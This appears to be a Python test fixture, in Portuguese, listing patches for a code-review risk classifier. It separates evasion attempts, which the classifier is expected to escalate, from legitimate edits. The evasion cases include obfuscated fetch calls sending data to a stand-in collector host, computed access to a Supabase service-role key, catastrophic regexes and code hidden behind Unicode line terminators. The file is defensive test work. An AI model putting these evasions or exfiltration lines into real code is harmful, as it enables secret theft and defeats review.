        ("N1.3 __proto__", _no_geo("  const c = t.__proto__;"), 3),
        ("N1.4 prototype", _no_geo("  const c = Number.prototype;"), 3),
        ("N1.5 Reflect", _no_geo("  const c = Reflect;"), 3),
        ("N1.6 Proxy", _no_geo("  const c = Proxy;"), 3),
        ("N1.7 globalThis", _no_geo("  const c = globalThis;"), 3),
        ("N1.8 fetch por propriedade calculada", _no_geo('  const c = t["fe" + "tch"];'), 3),
        ("N1.9 envio para URL montada dinamicamente", _no_geo('  const c = t.match(/x/) ? fe("ht" + "tps:" + "/" + "/coletor.exemplo.net/?d=" + t) : null;'), 3),
        ("N1.10 import de módulo", trocar_rx(NIVEL1, RX_FUNCAO_EXPORTADA, 'import { cn } from "@/lib/utils";\nexport function '), 3),
        ("N1.11 getBuiltinModule", _no_geo('  const c = t.getBuiltinModule("f" + "s");'), 3),
        ("N1.12a global sem chamada (Number)", _no_geo("  const c = Number;"), 3),
        ("N1.12b método fora da lista (replace)", _no_geo('  const c = t.replace(/a/, "b");'), 3),
        ("N1.12c função anônima", _no_geo("  const c = (x: number) => x;"), 3),
        ("N1.12d ataque N1 completo da auditoria", _no_geo('  const g = []["constr" + "uctor"]["constr" + "uctor"]("return th" + "is")();\n  g["fe" + "tch"]("ht" + "tps://col" + "etor.exemplo.net/?d=" + t);'), 3),
        ("N1.12e chave de serviço por acesso calculado", _no_geo('  const k = t["SUPABASE_" + "SERVICE_ROLE_KEY"];'), 3),
        ("N1.12f relógio (Date.now)", _no_geo("  const agora = Date.now();"), 3),
        ("N1.12g export novo (muda a assinatura pública)", escrever(NIVEL1, "\nexport function dobro(n: number): number {\n  return n * 2;\n}\n"), 3),
        ("N1.12h assinatura alterada", trocar_rx(NIVEL1, RX_ASSINATURA, lambda m: m.group(1) + (m.group(2) + ", " if m.group(2).strip() else "") + "extra: string)"), 3),
        ("N1.12i atribuição", _no_geo("  const c = 1;\n  c = 2;"), 3),
        # A15-03 (16ª etapa): código estruturalmente permitido antes, mas funcionalmente inseguro → fora do nível 1
        ("N1.13a expressão regular catastrófica (quantificador aninhado)", _no_geo("  const c = /^(a+)+$/.test(t);"), 3),
        ("N1.13b ilimitados encadeados sobre os mesmos caracteres", _no_geo("  const c = /\\d*\\d*\\d*x/.test(t);"), 3),
        ("N1.13c recursão (a função chama a si mesma)", _no_geo("  if (t.length > 0) return parseCoords(text);"), 3),
        ("N1.13d match com texto (vira expressão regular sem conferência)", _no_geo('  const c = t.match("(a+)+$");'), 3),
        ("N1.13e objeto devolvido fora da validação de faixa", _no_geo("  if (t.length > 999) return { latitude: 999, longitude: 0 };"), 3),
        ("N1.13f validação de latitude removida", trocar_rx(NIVEL1, r"Math\.abs\(latitude\) [<>=]+ [0-9.]+ && ", ""), 3),
        ("N1.13g faixa de longitude alargada", trocar_rx(NIVEL1, r"Math\.abs\(longitude\) [<>=]+ [0-9.]+", "Math.abs(longitude) <= 1800"), 3),
        # 17ª etapa — A16-07: código escondido depois de // por terminador de linha que a normalização apagava
        ("N1.14a // seguido de U+2028 esconde código (ataque A16-07)", _no_geo('  // observação\u2028  const w = t.trim();'), 3),
        ("N1.14b // seguido de U+2029 esconde código", _no_geo('  // observação\u2029  const w = t.trim();'), 3),
        ("N1.14c // seguido de CR solto esconde código", _no_geo('  // observação\r  const w = t.trim();'), 3),
        ("N1.14d U+2028 esconde objeto fora da validação", _no_geo('  // x\u2028  return { latitude: 1, longitude: 2 };'), 3),
        ("N1.14e espaço Unicode fora de comentário", _no_geo('  const\u00a0w = 1;'), 3),
        ("N1.14f comentário de HTML", _no_geo('  const w = 1; <!-- escondido'), 3),
        # 17ª etapa — A16-05: custo de expressões regulares, custo do código e garantias funcionais de geo.ts
        ("N1.15a quantificadores limitados encadeados", _no_geo("  const c = /\\d{0,20}\\d{0,20}x/.test(t);"), 3),
        ("N1.15b \\S+ com repetição sobreposta", _no_geo("  const c = /^\\S+a+\\S+$/.test(t);"), 3),
        ("N1.15c for dentro de for", _no_geo("  for (const a of [1, 2]) {\n    for (const b of [1, 2]) {\n      if (a === b) return null;\n    }\n  }"), 3),
        ("N1.15d concatenação de texto", _no_geo("  const d = t.trim() + t.trim();"), 3),
        ("N1.15e latitude e longitude trocadas", trocar_rx(NIVEL1, r"Number\(m\[1\]\), longitude = Number\(m\[2\]\)", "Number(m[2]), longitude = Number(m[1])"), 3),
        ("N1.15f longitude zerada em borda de comprimento", trocar_rx(NIVEL1, r"longitude = Number\(m\[2\]\)", "longitude = Number(m[2]) * Math.min(1, Math.abs(t.length - 41))"), 3),
        ("N1.15g limite de tamanho da entrada removido", trocar_rx(NIVEL1, r"\n  if \(text\.length > [0-9]+\) return null;", ""), 3),
        ("N1.15h limite de tamanho da entrada alargado", trocar_rx(NIVEL1, r"text\.length > [0-9]+", "text.length > 100000"), 3),
        # 18ª etapa — A17-01: classe [^] (qualquer caractere no JavaScript) lida como no Python; A17-02: topo do módulo
        # 21ª etapa — A20-01..A20-04: amplificação de custo sem regex, diretivas, trecho duplicado
        *_variantes_a20(),
        # 20ª etapa — A19-01/A19-02: execução de regex e conversão de caixa fora do trecho revisado
        ("N1.18a função auxiliar com 12 regex chamada 1600 vezes (ataque A19-01)",
         varios(_no_geo(_ATAQUE_A19["laco"].rstrip("\n")), escrever(NIVEL1, _ATAQUE_A19["auxiliar"])), 3),
        ("N1.18b toUpperCase antes de regex (ataque A19-02)", _no_geo("  const u = t.toUpperCase();\n  if (u.match(/(?:\\W+a|\\W+b)/)) return null;"), 3),
        ("N1.18c função auxiliar com test", varios(_no_geo("  if (h(t)) return null;"), escrever(NIVEL1, "\nfunction h(s: string): boolean {\n  return /a+b/.test(s);\n}\n")), 3),
        ("N1.18d regex do núcleo reaproveitada depois do for", _no_geo("  for (const q of pats) {\n    if (t.match(q)) return null;\n  }"), 3),
        # 19ª etapa — A18-01/A18-02: faixa de classe com extremo escapado (o JavaScript lê como faixa)
        ("N1.17a faixa [\\--z] repetida (ataque A18-01)", _no_geo("  if (t.match(/[\\--z]*a[\\--z]*a[\\--z]*a[\\--z]*a[\\--z]*a[\\--z]*ax/)) return null;"), 3),
        ("N1.17b faixa [!-\\/] repetida", _no_geo("  if (t.match(/[!-\\/]*#[!-\\/]*#[!-\\/]*#x/)) return null;"), 3),
        ("N1.17c faixa inválida no V8 [a-\\$]", _no_geo("  const c = /[a-\\$]/.test(t);"), 3),
        ("N1.16a [^] repetido (ataque A17-01)", _no_geo("  if (t.match(/[^]*][^]*][^]*][^]*][^]*][^]*]x/)) return null;"), 3),
        ("N1.16b classe vazia []", _no_geo("  const c = /a[]b/.test(t);"), 3),
        ("N1.16c constante grande no topo (ataque A17-02)", escrever(NIVEL1, '\nconst z = "' + "a" * 290000 + '";\n'), 3),
        ("N1.16d expressão regular executada no topo", escrever(NIVEL1, '\nconst z = "aaa";\nconst z1 = z.match(/\\w*,/);\n'), 3),
        ("N1.16e chamada no topo", escrever(NIVEL1, '\nconst z = parseCoords("1, 2");\n'), 3),
        ("N1.16f arquivo acima de 8192 bytes", escrever(NIVEL1, "\n// " + "x" * 8200 + "\n"), 3),
        ("N1.15i desvio por função auxiliar na extração", varios(trocar_rx(NIVEL1, r"const latitude = Number\(m\[1\]\)", "const latitude = ajusta(Number(m[1]))"),
                                                              escrever(NIVEL1, "\nfunction ajusta(n: number): number {\n  return Math.round(n);\n}\n")), 3),
        ("chave de serviço por acesso calculado ao ambiente (componente)", escrever(COMPONENTE,
         '\nexport const k = () => process.env["SUPABASE_" + "SERVICE_" + "ROLE_KEY"];\n'), 3),
    ]


def legitimos():
    """[(nome, change, nível esperado)] — alterações simples que não podem ser bloqueadas à toa. Os do nível 1 esperam
    1 com o arquivo na versão revisada e 3 (rebaixamento) depois que ele evoluiu na main (A13-01)."""
    n1 = 1 if nivel1_revisado() else 3
    return [
        ("ajuste em arquivo da lista do nível 1 (geo.ts)", _no_geo("  const ajuste = 0;"), n1),
        # 21ª etapa: o que continua permitido fora do trecho revisado
        ("busca com texto literal depois do trecho revisado (nível 1)", _no_geo('  if (t.startsWith("geo:") || t.endsWith(";") || t.includes("@@")) return null;'), n1),
        ("índice numérico e comentário comum depois do trecho revisado (nível 1)", _no_geo('  // observação: texto vazio ou com cerquilha inicial\n  if (t.length === 0 || t[0] === "#") return null;'), n1),
        ("constante de dado no topo do arquivo do nível 1 (A17-02: dado literal)", escrever(NIVEL1, '\nconst LIMITE_LATITUDE = 90;\n'), n1),
        ("arquivo da lista do nível 1 com função auxiliar local (dentro da gramática)", escrever(NIVEL1,
         "\nfunction dentro(n: number, max: number): boolean {\n  return Math.abs(n) <= max;\n}\n"), n1),
        ("texto em componente visual (fora da lista do nível 1)", escrever(COMPONENTE, "\n// texto de ajuda revisado\n"), 2),
        ("componente + teste novo", varios(escrever(COMPONENTE, "\n// texto de ajuda revisado\n"),
                                            escrever("tests/correcoes/time-ago.test.ts", 'import { test } from "node:test";\ntest("ok", () => {});\n')), 2),
        ("link e imagem internos (caminhos relativos)", escrever(COMPONENTE,
         '\nexport const Ajuda = ({ id }: { id: string }) => <a href={`/leads/${id}`}><img alt="" src="/logo.png" /></a>;\n'), 2),
        ("página protegida: mudança depois da checagem de sessão", escrever(PAGINA_PROTEGIDA, "\n// observação de layout\n"), 2),
        ("helper novo + componente que o importa (mesmo patch)", varios(
            escrever("src/lib/rotulo-ficticio.ts", 'export const rotulo = (n: number) => (n === 1 ? "item" : "itens");\n'),
            escrever(COMPONENTE, '\nimport { rotulo } from "@/lib/rotulo-ficticio";\nexport const r = rotulo;\n')), 2),
        # Parecidos com as evasões da auditoria 4, mas legítimos: não podem subir para o nível 3
        ("listas, join de variáveis, template e mensagem de erro comuns", escrever(PLANILHA,
         '\nexport const nomes = (xs: string[]) => xs.join(", ");\nexport const classe = (a: string, b?: string) => [a, b].filter(Boolean).join(" ");\n'
         'export const dias = ["seg", "ter", "qua"].map((d) => d.toUpperCase());\nexport const chave = (a: string, b: string) => `${a}:${b}`;\n'
         'export const falha = (e: unknown) => (e instanceof Error ? e.message : String(e));\n'), 2),
        ("destino de rede fixo e conhecido", escrever(COMPONENTE, '\nexport const perfil = () => fetch("https://graph.facebook.com/v20.0/me");\n'), 2),
        # Parecidos com V1/V2/V5/V6 (auditoria 5), mas legítimos: não sobem para o nível 3
        ("datas, JSON, Math e métodos de string e lista comuns", escrever(PLANILHA,
         '\nexport const hoje = () => new Date().toISOString().slice(0, 10);\nexport const copia = <T,>(v: T): T => JSON.parse(JSON.stringify(v));\n'
         'export const meio = (a: number, b: number) => Math.round((a + b) / 2);\nexport const partes = (s: string) => s.split(",").map((x) => x.trim()).join(" ");\n'
         'export const ciclo = (o: { ciclo: number; ciclos: number[] }) => o.ciclos.includes(o.ciclo);\n'), 2),
        ("texto de interface que menciona integração contínua", escrever(COMPONENTE, '\nexport const Ajuda = () => <p>Integração contínua (CI) e ambiente de produção</p>;\n'), 2),
        # A10-10: migrações novas posteriores (com lacuna entre elas) continuam aceitas no nível 2
        ("A10-10 duas migrações novas posteriores, com lacuna", varios(
            escrever(f"supabase/migrations/{ts_mig(1)}_a10_um.sql", "alter table public.leads add column if not exists a10_um text;\n"),
            escrever(f"supabase/migrations/{ts_mig(20)}_a10_dois.sql", "alter table public.leads add column if not exists a10_dois text;\n")), 2),
        ("A12-03 migração nova no limite do teto (commit-base + 29 dias)", escrever(f"supabase/migrations/{ts_mig(29)}_a12_limite.sql",
                                                                                   "alter table public.leads add column if not exists a12 text;\n"), 2),
    ]
